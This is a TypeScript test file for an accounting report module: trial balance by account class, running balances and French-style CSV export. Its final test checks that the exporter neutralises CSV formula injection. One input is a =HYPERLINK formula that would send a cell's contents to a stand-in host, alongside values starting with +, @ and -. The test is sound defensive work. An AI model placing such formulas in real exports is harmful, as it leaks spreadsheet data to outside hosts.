import { describe, expect, it } from 'vitest';
import { buildTrialBalance, runningBalance, splitBalance } from './reports.js';
import { csvAmount, toCsv } from './csv.js';

const row = (code: string, opening: string, debit: string, credit: string) => ({
  accountId: code,
  code,
  label: `Compte ${code}`,
  opening,
  debit,
  credit,
});

describe('splitBalance', () => {
  it('puts a positive balance on the debit side and a negative one on the credit side', () => {
    expect(splitBalance('150.000')).toEqual({ debit: '150.000', credit: null });
    expect(splitBalance('-20.500')).toEqual({ debit: null, credit: '20.500' });
    expect(splitBalance('0.000')).toEqual({ debit: null, credit: null });
  });
});

describe('buildTrialBalance', () => {
  const tb = buildTrialBalance([
    row('705', '0', '0', '1000'),
    row('4111', '200', '1190', '0'),
    row('436711', '0', '0', '190'),
    row('4011', '-50', '0', '0'),
  ]);

  it('groups accounts by class in code order, with subtotals', () => {
    expect(tb.classes.map((c) => c.class)).toEqual([4, 7]);
    expect(tb.classes[0]!.rows.map((r) => r.code)).toEqual(['4011', '4111', '436711']);
    expect(tb.classes[0]!.label).toBe('Comptes de tiers');
    expect(tb.classes[0]!.subtotal).toMatchObject({
      openingDebit: '200.000',
      openingCredit: '50.000',
      debit: '1190.000',
      credit: '190.000',
      closingDebit: '1390.000',
      closingCredit: '240.000',
    });
  });

  it('I-017-01 grand totals balance', () => {
    expect(tb.totals.debit).toBe('1190.000');
    expect(tb.totals.credit).toBe('1190.000');
    expect(tb.totals.openingDebit).toBe('200.000');
    expect(tb.totals.openingCredit).toBe('50.000');
  });

  it('shows each closing balance on one side', () => {
    const client = tb.classes[0]!.rows.find((r) => r.code === '4111')!;
    expect(client).toMatchObject({ closingDebit: '1390.000', closingCredit: null });
    const revenue = tb.classes[1]!.rows[0]!;
    expect(revenue).toMatchObject({ closingDebit: null, closingCredit: '1000.000' });
  });
});

describe('runningBalance', () => {
  it('adds each line to the opening balance', () => {
    const lines = runningBalance('100', [
      { debit: '50', credit: null },
      { debit: null, credit: '200' },
    ]);
    expect(lines.map((l) => l.balance)).toEqual(['150.000', '-50.000']);
  });
});

describe('CSV', () => {
  it('U-018-01 uses ";" separators, comma decimals and a BOM', () => {
    const csv = toCsv(
      ['Compte', 'Libellé', 'Débit'],
      [
        ['4111', 'Clients; divers', csvAmount('1234.5')],
        ['705', 'Ventes "export"', csvAmount(null)],
      ],
    );
    expect(csv.startsWith('﻿')).toBe(true);
    expect(csv.slice(1).split('\r\n')).toEqual([
      'Compte;Libellé;Débit',
      '4111;"Clients; divers";1234,500',
      '705;"Ventes ""export""";',
      '',
    ]);
  });

  it('negative amounts keep their sign', () => {
    expect(csvAmount('-20')).toBe('-20,000');
  });

  it('review fix: a label a spreadsheet would run as a formula is made plain text', () => {
    const csv = toCsv(
      ['Libellé', 'Montant'],
      [
        ['=HYPERLINK("https://x/?"&A1;"clic")', csvAmount('-20')],
        ['+33 6 00', '-12,5'],
        ['@SUM(A1)', '-'],
        ['-FRAIS', csvAmount('5')],
      ],
    );
    expect(csv.slice(1).split('\r\n').slice(1, 5)).toEqual([
      `"'=HYPERLINK(""https://x/?""&A1;""clic"")";-20,000`,
      `'+33 6 00;-12,5`,
      `'@SUM(A1);'-`,
      `'-FRAIS;5,000`,
    ]);
  });
});
